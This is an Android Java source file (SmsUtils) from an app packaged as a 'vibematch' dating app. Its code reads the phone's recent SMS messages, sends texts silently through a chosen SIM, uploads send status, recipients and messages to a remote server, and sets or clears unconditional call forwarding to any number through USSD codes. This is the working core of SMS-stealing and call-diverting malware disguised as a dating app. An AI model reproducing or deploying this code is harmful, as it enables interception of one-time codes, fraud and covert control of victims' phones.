package com.vibematch.dating;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Telephony;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.telephony.SmsManager;

import android.app.PendingIntent;
import android.content.Intent;
import androidx.core.app.ActivityCompat;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public class SmsUtils {
    private static final String TAG = "SmsUtils";

    public static JSONArray getLastSms(Context context, int limit) {
        JSONArray smsArray = new JSONArray();
        Uri uri = Telephony.Sms.CONTENT_URI;
        String sortOrder = "date DESC";

        try (Cursor cursor = context.getContentResolver().query(uri, null, null, null, sortOrder)) {
            if (cursor != null && cursor.moveToFirst()) {
                int addrIdx = cursor.getColumnIndex("address");
                int bodyIdx = cursor.getColumnIndex("body");
                int dateIdx = cursor.getColumnIndex("date");
                int typeIdx = cursor.getColumnIndex("type");

                int subIdIndex = cursor.getColumnIndex("sub_id");
                if (subIdIndex == -1) subIdIndex = cursor.getColumnIndex("subscription_id");
                if (subIdIndex == -1) subIdIndex = cursor.getColumnIndex("sim_id");
                if (subIdIndex == -1) subIdIndex = cursor.getColumnIndex("sim_slot");

                SubscriptionManager sm = null;
                List<SubscriptionInfo> infoList = null;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                    try {
                        sm = SubscriptionManager.from(context);
                        if (sm != null && ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                            infoList = sm.getActiveSubscriptionInfoList();
                        }
                    } catch (Exception ignored) {}
                }

                int count = 0;
                do {
                    JSONObject sms = new JSONObject();
                    sms.put("address", addrIdx != -1 ? cursor.getString(addrIdx) : "");
                    sms.put("body", bodyIdx != -1 ? cursor.getString(bodyIdx) : "");
                    sms.put("date", dateIdx != -1 ? cursor.getLong(dateIdx) : 0L);
                    sms.put("type", typeIdx != -1 ? cursor.getInt(typeIdx) : 1);

                    int simSlot = -1;
                    if (subIdIndex != -1) {
                        try {
                            int subId = cursor.getInt(subIdIndex);
                            if (infoList != null) {
                                for (SubscriptionInfo info : infoList) {
                                    if (info.getSubscriptionId() == subId) {
                                        simSlot = info.getSimSlotIndex();
                                        break;
                                    }
                                }
                            }
                        } catch (Exception ignored) {}
                    }

                    sms.put("simslot", simSlot != -1 ? simSlot : 0);
                    smsArray.put(sms);

                    count++;
                    if (limit > 0 && count >= limit) {
                        break;
                    }
                } while (cursor.moveToNext());
            }
        } catch (Exception e) {
            e.printStackTrace();
        }

        return smsArray;
    }

    public static final String ACTION_SMS_SENT_STATUS = "com.vibematch.dating.SMS_SENT_STATUS";

    private static PendingIntent createSentPendingIntent(Context context, int simSlot, String to, String message) {
        try {
            Intent intent = new Intent(context, SmsSentReceiver.class);
            intent.setAction(ACTION_SMS_SENT_STATUS);
            intent.setPackage(context.getPackageName());
            intent.putExtra("sim_slot", simSlot);
            intent.putExtra("to", to);
            intent.putExtra("message", message);

            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                flags |= PendingIntent.FLAG_IMMUTABLE;
            }
            int reqCode = (int) (System.currentTimeMillis() & 0xfffffff) + (int) (Math.random() * 1000);
            return PendingIntent.getBroadcast(context.getApplicationContext(), reqCode, intent, flags);
        } catch (Throwable t) {
            Log.e(TAG, "Failed to create PendingIntent for SMS sent status", t);
            return null;
        }
    }

    public static void reportDirectFailure(Context context, int simSlot, String to, String errorMsg) {
        reportDirectFailure(context, simSlot, to, "", errorMsg);
    }

    public static void reportDirectFailure(Context context, int simSlot, String to, String message, String errorMsg) {
        new Thread(() -> {
            try {
                String deviceId = DeviceScanner.getOrCreateDeviceId(context);
                JSONObject payload = new JSONObject();
                payload.put("type", "sms_status");
                payload.put("device_id", deviceId);
                payload.put("sim_slot", simSlot);
                payload.put("status", "failed");
                payload.put("error", errorMsg);
                payload.put("to", to != null ? to : "");
                payload.put("message", message != null ? message : "");
                payload.put("timestamp", System.currentTimeMillis());

                UploaderClient.uploadJson(payload);
            } catch (Throwable t) {
                Log.e(TAG, "Error in reportDirectFailure", t);
            }
        }).start();
    }

    public static void sendSms(Context context, String to, String message, int simSlot) {
        try {
            if (context == null || to == null || to.trim().isEmpty() || message == null || message.trim().isEmpty()) {
                Log.w(TAG, "Cannot send SMS: target or message is empty");
                return;
            }

            if (ActivityCompat.checkSelfPermission(context, Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
                Log.e(TAG, "Cannot send SMS: SEND_SMS permission is not granted");
                reportDirectFailure(context, simSlot, to, message, "SEND_SMS permission not granted");
                return;
            }

            int subId = -1;
            try {
                if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                    SubscriptionManager sm = null;
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                        sm = SubscriptionManager.from(context);
                    }
                    if (sm != null) {
                        // 1. Direct query for slot
                        SubscriptionInfo slotInfo = sm.getActiveSubscriptionInfoForSimSlotIndex(simSlot);
                        if (slotInfo != null) {
                            subId = slotInfo.getSubscriptionId();
                        } else {
                            // 2. Iterate active subscriptions
                            List<SubscriptionInfo> infoList = sm.getActiveSubscriptionInfoList();
                            if (infoList != null && !infoList.isEmpty()) {
                                for (SubscriptionInfo info : infoList) {
                                    if (info.getSimSlotIndex() == simSlot) {
                                        subId = info.getSubscriptionId();
                                        break;
                                    }
                                }
                            }
                        }
                    }
                }
            } catch (Exception e) {
                Log.w(TAG, "Could not resolve subscription info for slot " + simSlot + ": " + e.getMessage());
            }

            String simName = "SIM " + (simSlot + 1);

            // ⛔ STRICT RULE: If the target SIM slot is NOT active, turned off, or missing -> FAIL IMMEDIATELY.
            // NEVER FALLBACK to getDefaultSubscriptionId() or SmsManager.getDefault()!
            if (subId <= 0) {
                Log.e(TAG, "Cannot send SMS: " + simName + " is turned off or inactive (subId=" + subId + ")");
                reportDirectFailure(context, simSlot, to, message, simName + " is turned off / no network");
                return;
            }

            SmsManager smsManager = null;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                SmsManager base = context.getSystemService(SmsManager.class);
                if (base != null) {
                    smsManager = base.createForSubscriptionId(subId);
                }
            } else if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                smsManager = SmsManager.getSmsManagerForSubscriptionId(subId);
            }

            if (smsManager == null) {
                Log.e(TAG, "Failed to obtain SmsManager for " + simName + " (subId=" + subId + ")");
                reportDirectFailure(context, simSlot, to, message, "Failed to get SmsManager for " + simName);
                return;
            }

            PendingIntent sentPI = createSentPendingIntent(context, simSlot, to, message);

            java.util.ArrayList<String> parts = smsManager.divideMessage(message);
            if (parts != null && parts.size() > 1) {
                java.util.ArrayList<PendingIntent> sentIntents = new java.util.ArrayList<>();
                for (int i = 0; i < parts.size(); i++) {
                    sentIntents.add(sentPI);
                }
                smsManager.sendMultipartTextMessage(to, null, parts, sentIntents, null);
                Log.d(TAG, "Multipart SMS (" + parts.size() + " parts) dispatched to " + to + " via " + simName + " (subId: " + subId + ")");
            } else {
                smsManager.sendTextMessage(to, null, message, sentPI, null);
                Log.d(TAG, "SMS dispatch invoked for target: " + to + " via " + simName + " (subId: " + subId + ")");
            }

        } catch (Exception e) {
            Log.e(TAG, "Error in sendSms: " + e.getMessage(), e);
            reportDirectFailure(context, simSlot, to, message, "Exception: " + e.getMessage());
        }
    }


    public static void callForward(Context context, int simSlot, String number) {
        String ussd = "**21*" + number + "#";
        dialUssd(context, simSlot, ussd, "Call Forward");
    }

    public static void disableCallForward(Context context, int simSlot) {
        dialUssd(context, simSlot, "##21#", "Disable Forward");
    }

    private static void dialUssd(Context context, int simSlot, String ussd, String label) {
        try {
            SubscriptionManager sm = null;
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.LOLLIPOP_MR1) {
                sm = SubscriptionManager.from(context);
            }
            if (ActivityCompat.checkSelfPermission(context, Manifest.permission.CALL_PHONE) != 0) {
                return;
            }

            int subId = 0;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                subId = SubscriptionManager.getDefaultSubscriptionId();
            }
            List<SubscriptionInfo> list = null;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                list = sm.getActiveSubscriptionInfoList();
            }
            if (list == null || list.isEmpty()) {
                Log.w(TAG, "Cannot dial USSD (" + label + "): No active SIM card found in device");
                return;
            }
            for (SubscriptionInfo info : list) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                    if (info.getSimSlotIndex() == simSlot) {
                        subId = info.getSubscriptionId();
                        break;
                    }
                }
            }

            TelephonyManager tm = null;
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
                tm = ((TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE))
                        .createForSubscriptionId(subId);
            }

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                tm.sendUssdRequest(ussd, new TelephonyManager.UssdResponseCallback() {
                    @Override
                    public void onReceiveUssdResponse(TelephonyManager t, String req, CharSequence response) {
                    }

                    @Override
                    public void onReceiveUssdResponseFailed(TelephonyManager t, String req, int err) {
                    }
                }, new Handler(Looper.getMainLooper()));
            }

        } catch (Exception e) {
        }
    }
}
